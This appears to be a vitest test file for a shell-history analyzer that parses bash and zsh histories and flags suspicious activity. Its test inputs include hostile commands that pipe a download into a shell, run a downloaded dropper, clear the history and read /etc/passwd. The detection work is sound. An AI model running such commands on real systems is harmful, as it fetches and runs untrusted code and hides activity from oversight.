import { describe, expect, it } from 'vitest';
import { analyzeHistory, BURST_WINDOW, loadHistory, parseHistory, programOf } from './history';

const lines = (s: string) => s.split('\n');
const analyze = (s: string) => analyzeHistory(parseHistory(lines(s)));

describe('parseHistory: bash', () => {
  it('reads time-stamped entries', () => {
    const p = parseHistory(lines('#1700000000\nls -la\n#1700000010\ncd /tmp'));
    expect(p.format).toBe('bash');
    expect(p.entries.map((e) => [e.n, e.line, e.command, e.epoch, e.stamp])).toEqual([
      [1, 1, 'ls -la', 1700000000, '#1700000000'],
      [2, 3, 'cd /tmp', 1700000010, '#1700000010'],
    ]);
    expect(p.timestamped).toBe(2);
    expect(p.untimestamped).toBe(0);
    expect(p.firstEpoch).toBe(1700000000);
    expect(p.lastEpoch).toBe(1700000010);
  });

  it('keeps lines after a time stamp together and flags them as ambiguous', () => {
    const p = parseHistory(lines('#1700000000\nfor i in 1 2; do\n echo $i\ndone\n#1700000005\nls'));
    expect(p.entries).toHaveLength(2);
    expect(p.entries[0].command).toBe('for i in 1 2; do\n echo $i\ndone');
    expect(p.entries[0].lineCount).toBe(3);
    expect(p.entries[0].epoch).toBe(1700000000);
    expect(p.multiLine).toBe(1);
  });

  it('treats lines before the first time stamp as untimestamped commands', () => {
    const p = parseHistory(lines('whoami\nid\n#1700000000\nls'));
    expect(p.entries.map((e) => [e.command, e.epoch])).toEqual([['whoami', null], ['id', null], ['ls', 1700000000]]);
    expect(p.untimestamped).toBe(2);
    expect(p.timestamped).toBe(1);
  });

  it('counts blank lines and time stamps without a command', () => {
    const p = parseHistory(lines('#1700000000\n\n#1700000001\nls\n\n#1700000002'));
    expect(p.entries.map((e) => e.command)).toEqual(['ls']);
    expect(p.blankLines).toBe(2);
    expect(p.orphanStamps).toBe(2);
    expect(p.lines).toBe(6);
  });

  it('counts time stamps that go backwards (concurrent shells, clock changes, edits)', () => {
    const p = parseHistory(lines('#1700000100\na\n#1700000200\nb\n#1700000150\nc\n#1700000160\nd'));
    expect(p.outOfOrder).toBe(1);
    expect(p.firstEpoch).toBe(1700000100);
    expect(p.lastEpoch).toBe(1700000200);
  });

  it('keeps comments typed at the prompt as commands', () => {
    const p = parseHistory(lines('#1700000000\n# remember to rotate keys\n#12345'));
    expect(p.entries).toHaveLength(1);
    expect(p.entries[0].command).toBe('# remember to rotate keys\n#12345');
  });

  it('strips a byte-order mark', () => {
    const p = parseHistory(['﻿#1700000000', 'ls']);
    expect(p.format).toBe('bash');
    expect(p.entries[0].epoch).toBe(1700000000);
  });
});

describe('parseHistory: zsh and plain', () => {
  it('reads extended zsh history with duration', () => {
    const p = parseHistory(lines(': 1700000000:0;ls -la\n: 1700000001:12;make build'));
    expect(p.format).toBe('zsh');
    expect(p.entries.map((e) => [e.command, e.epoch, e.elapsed])).toEqual([['ls -la', 1700000000, 0], ['make build', 1700000001, 12]]);
    expect(p.entries[0].stamp).toBe(': 1700000000:0;');
  });

  it('joins backslash continuations but not an escaped trailing backslash', () => {
    const p = parseHistory(lines(': 1700000000:0;echo a\\\nb\n: 1700000001:0;echo \\\\\n: 1700000002:0;ls'));
    expect(p.entries.map((e) => e.command)).toEqual(['echo a\nb', 'echo \\\\', 'ls']);
    expect(p.entries[0].lineCount).toBe(2);
    expect(p.entries[0].line).toBe(1);
    expect(p.entries[1].line).toBe(3);
    expect(p.multiLine).toBe(1);
  });

  it('keeps an entry that contains a carriage return or line separator', () => {
    const p = parseHistory([': 1700000000:0;echo a\rb', ': 1700000001:0;echo c\u2028d']);
    expect(p.entries.map((e) => [e.command, e.epoch])).toEqual([['echo a\rb', 1700000000], ['echo c\u2028d', 1700000001]]);
  });

  it('accepts plain lines mixed into an extended zsh file', () => {
    const p = parseHistory(lines('old command\n: 1700000000:0;ls'));
    expect(p.format).toBe('zsh');
    expect(p.entries.map((e) => [e.command, e.epoch])).toEqual([['old command', null], ['ls', 1700000000]]);
  });

  it('reads plain history, one command per line', () => {
    const p = parseHistory(lines('ls\n\ncd /tmp\nwhoami'));
    expect(p.format).toBe('plain');
    expect(p.entries.map((e) => e.command)).toEqual(['ls', 'cd /tmp', 'whoami']);
    expect(p.blankLines).toBe(1);
    expect(p.timestamped).toBe(0);
    expect(p.firstEpoch).toBeNull();
  });

  it('recognises fish history as unsupported instead of misreading it', () => {
    const p = parseHistory(lines('- cmd: ls -la\n  when: 1700000000\n- cmd: cd /tmp\n  when: 1700000005\n  paths:\n    - /tmp'));
    expect(p.unsupported).toBe('fish');
    expect(p.entries).toHaveLength(0);
  });

  it('flags commands longer than the rule limit', () => {
    const p = parseHistory(['echo ' + 'a'.repeat(5000), 'ls']);
    expect(p.truncatedCommands).toBe(1);
    expect(p.entries[0].command.length).toBe(5005);
  });
});

describe('parseHistory: hostile input', () => {
  it('splits an endless run of zsh continuation lines instead of joining it quadratically', () => {
    const t0 = performance.now();
    const p = parseHistory([': 1700000000:0;echo a\\', ...Array.from({ length: 50_000 }, () => 'b\\')]);
    expect(performance.now() - t0).toBeLessThan(1500);
    expect(p.entries.length).toBeGreaterThan(20);
    expect(Math.max(...p.entries.map((e) => e.lineCount))).toBeLessThanOrEqual(2000);
  });

  it('handles a bash file that is one huge group and a file of only time stamps', () => {
    const t0 = performance.now();
    const a = parseHistory(['#1700000000', ...Array.from({ length: 100_000 }, (_, i) => `echo ${i}`)]);
    expect(a.entries).toHaveLength(1);
    expect(a.entries[0].lineCount).toBe(100_000);
    const b = parseHistory(Array.from({ length: 100_000 }, (_, i) => `#${1700000000 + i}`));
    expect(b.entries).toHaveLength(0);
    expect(b.orphanStamps).toBe(100_000);
    expect(performance.now() - t0).toBeLessThan(1500);
  });
});

describe('loadHistory', () => {
  it('reads CRLF text and reports its size', async () => {
    const { parse, read } = await loadHistory('#1700000000\r\nls\r\n#1700000001\r\npwd\r\n');
    expect(parse.entries.map((e) => e.command)).toEqual(['ls', 'pwd']);
    expect(read.lines).toBe(4);
  });
});

describe('programOf', () => {
  it.each([
    ['ls -la', 'ls'],
    ['sudo -u root /usr/bin/nmap -sV x', 'nmap'],
    ['FOO=bar BAZ=1 python3 x.py', 'python3'],
    ['nohup ./run.sh &', 'run.sh'],
    ['# a comment', '(comment)'],
    ['(cd /tmp; ls)', 'cd'],
    ['/usr/local/bin/tool --x', 'tool'],
    ['', '(empty)'],
    ['time make -j4', 'make'],
    ['sudo -E -u bob timeout 5 nmap x', 'nmap'],
    ['nice -n 10 gzip big', 'gzip'],
    ['sudo -l', 'sudo'],
  ])('%s -> %s', (cmd, prog) => {
    expect(programOf(cmd)).toBe(prog);
  });
});

describe('analyzeHistory: findings', () => {
  it('attributes findings to the right entry and summarises by rule', async () => {
    const a = await analyze('ls\nwhoami\ncurl http://203.0.113.5/x.sh | sh\nhistory -c\nls');
    expect([...a.findings.keys()]).toEqual([2, 3, 4]);
    expect(a.findings.get(3)?.map((f) => f.rule)).toEqual(expect.arrayContaining(['pipe-to-shell', 'download-from-ip']));
    const rules = a.rules.map((r) => r.rule);
    expect(rules).toContain('history-tampering');
    expect(a.rules[0].severity).toBe('high');
    expect(a.bySeverity.info).toBe(1);
    expect(a.flaggedEntries).toBe(2); // discovery-only entries are informational, not flagged
    const hist = a.rules.find((r) => r.rule === 'history-tampering');
    expect(hist?.count).toBe(1);
    expect(hist?.items).toEqual([4]);
  });

  it('rule summaries are sorted by severity then count', async () => {
    const a = await analyze('useradd bob\nuseradd al\nhistory -c\nwhoami');
    const sev = a.rules.map((r) => r.severity);
    expect(sev).toEqual([...sev].sort((x, y) => ['critical', 'high', 'medium', 'low', 'info'].indexOf(x) - ['critical', 'high', 'medium', 'low', 'info'].indexOf(y)));
    expect(a.rules.find((r) => r.rule === 'account-create')?.count).toBe(2);
  });

  it('counts programs and repeated commands', async () => {
    const a = await analyze('ls\nls -la\nsudo ls\nls\ncd /tmp\nls');
    expect(a.programs[0]).toEqual(['ls', 5]);
    expect(a.repeated).toEqual([['ls', 3]]);
    expect(a.unique).toBe(4);
  });

  it('reports no findings for ordinary work', async () => {
    const a = await analyze('cd /opt/app\ngit pull\nmake\nsystemctl restart app\ntail -f /var/log/app.log');
    expect(a.findings.size).toBe(0);
    expect(a.rules).toEqual([]);
    expect(a.flaggedEntries).toBe(0);
  });

  it('honours cancellation', async () => {
    const ctl = new AbortController();
    ctl.abort();
    await expect(analyzeHistory(parseHistory(['ls']), { signal: ctl.signal })).rejects.toThrow();
  });
});

describe('analyzeHistory: download, chmod, run sequences', () => {
  it('links a download, a chmod and the run across entries', async () => {
    const a = await analyze('wget http://203.0.113.5/x.bin -O /tmp/x.bin\nls\nchmod +x /tmp/x.bin\n/tmp/x.bin');
    expect(a.chains).toHaveLength(1);
    expect(a.chains[0]).toEqual({ kind: 'download-chmod-run', file: 'x.bin', steps: [{ entry: 1, role: 'download' }, { entry: 3, role: 'chmod' }, { entry: 4, role: 'run' }], complete: true });
  });

  it('reports an incomplete sequence when the run is not seen', async () => {
    const a = await analyze('curl -o payload http://203.0.113.5/payload\nchmod 755 payload\nls');
    expect(a.chains).toHaveLength(1);
    expect(a.chains[0].complete).toBe(false);
    expect(a.chains[0].steps.map((s) => s.role)).toEqual(['download', 'chmod']);
  });

  it('handles all steps in one entry', async () => {
    const a = await analyze('wget http://203.0.113.5/dropper -O dropper && chmod +x dropper && ./dropper');
    expect(a.chains).toHaveLength(1);
    expect(a.chains[0].complete).toBe(true);
    expect(a.chains[0].steps).toEqual([{ entry: 1, role: 'download' }, { entry: 1, role: 'chmod' }, { entry: 1, role: 'run' }]);
  });

  it('does not report a chmod without a matching download', async () => {
    expect((await analyze('chmod +x deploy.sh\n./deploy.sh')).chains).toEqual([]);
    expect((await analyze('wget http://example.com/other.tgz\nchmod +x deploy.sh\n./deploy.sh')).chains).toEqual([]);
  });

  it('does not treat a non-executable chmod as a step', async () => {
    expect((await analyze('wget http://example.com/data.csv\nchmod 644 data.csv')).chains).toEqual([]);
  });

  it('does not link a run that came before the chmod in the same entry', async () => {
    const a = await analyze('wget http://203.0.113.5/tool.bin -O tool.bin\n./tool.bin ; chmod +x tool.bin');
    expect(a.chains).toHaveLength(1);
    expect(a.chains[0].complete).toBe(false);
  });

  it('ignores a download that is too far back', async () => {
    const filler = Array.from({ length: 40 }, (_, i) => `echo ${i}`).join('\n');
    const a = await analyze(`wget http://203.0.113.5/x.bin\n${filler}\nchmod +x x.bin\n./x.bin`);
    expect(a.chains).toEqual([]);
  });

  it('ignores very short or wildcard names', async () => {
    expect((await analyze('wget http://203.0.113.5/a\nchmod +x a\n./a')).chains).toEqual([]);
    expect((await analyze('wget http://203.0.113.5/x.bin\nchmod +x *.bin')).chains).toEqual([]);
  });
});

describe('analyzeHistory: discovery bursts', () => {
  const burst = ['whoami', 'id', 'uname -a', 'ifconfig', 'netstat -tulpn', 'ps aux', 'cat /etc/passwd'];

  it('finds a run of different discovery commands', async () => {
    const a = await analyze(['ls', ...burst, 'cd /tmp'].join('\n'));
    expect(a.bursts).toHaveLength(1);
    expect(a.bursts[0].from).toBe(2);
    expect(a.bursts[0].to).toBe(8);
    expect(a.bursts[0].commands).toBe(7);
    expect(a.bursts[0].programs).toEqual(['cat', 'id', 'ifconfig', 'netstat', 'ps', 'uname', 'whoami']);
    expect(a.bursts[0].seconds).toBeNull();
  });

  it('reports the time span when both ends are time-stamped', async () => {
    const text = burst.map((c, i) => `#${1700000000 + i * 4}\n${c}`).join('\n');
    const a = await analyze(text);
    expect(a.bursts).toHaveLength(1);
    expect(a.bursts[0].seconds).toBe(24);
  });

  it('ignores one command repeated', async () => {
    const a = await analyze(Array.from({ length: 8 }, () => 'ps aux').join('\n'));
    expect(a.bursts).toEqual([]);
  });

  it('ignores discovery commands spread thinly among other work', async () => {
    const parts: string[] = [];
    for (const c of burst) parts.push(c, ...Array.from({ length: BURST_WINDOW }, (_, i) => `echo ${i}`));
    expect((await analyze(parts.join('\n'))).bursts).toEqual([]);
  });

  it('merges overlapping windows into one burst', async () => {
    const more = ['last', 'w', 'env', 'hostname', 'arp -a'];
    const a = await analyze([...burst, ...more].join('\n'));
    expect(a.bursts).toHaveLength(1);
    expect(a.bursts[0].from).toBe(1);
    expect(a.bursts[0].to).toBe(12);
  });
});

describe('analyzeHistory: size', () => {
  it('analyses tens of thousands of entries quickly and reports progress', async () => {
    const cmds = ['ls -la', 'cd /var/www', 'git pull', 'systemctl status nginx', 'tail -n 50 /var/log/nginx/error.log', 'vim index.html', 'curl -s https://api.example.com/v1/items | jq .', 'docker ps', 'grep -r TODO src', 'chmod 644 file'];
    const text = Array.from({ length: 50_000 }, (_, i) => `#${1700000000 + i}\n${cmds[i % cmds.length]} ${i}`).join('\n');
    const parse = parseHistory(lines(text));
    expect(parse.entries).toHaveLength(50_000);
    let calls = 0;
    const t0 = performance.now();
    const a = await analyzeHistory(parse, { onProgress: () => { calls++; } });
    const ms = performance.now() - t0;
    expect(a.findings.size).toBe(0);
    expect(calls).toBeGreaterThan(0);
    expect(ms).toBeLessThan(15_000);
  });
});
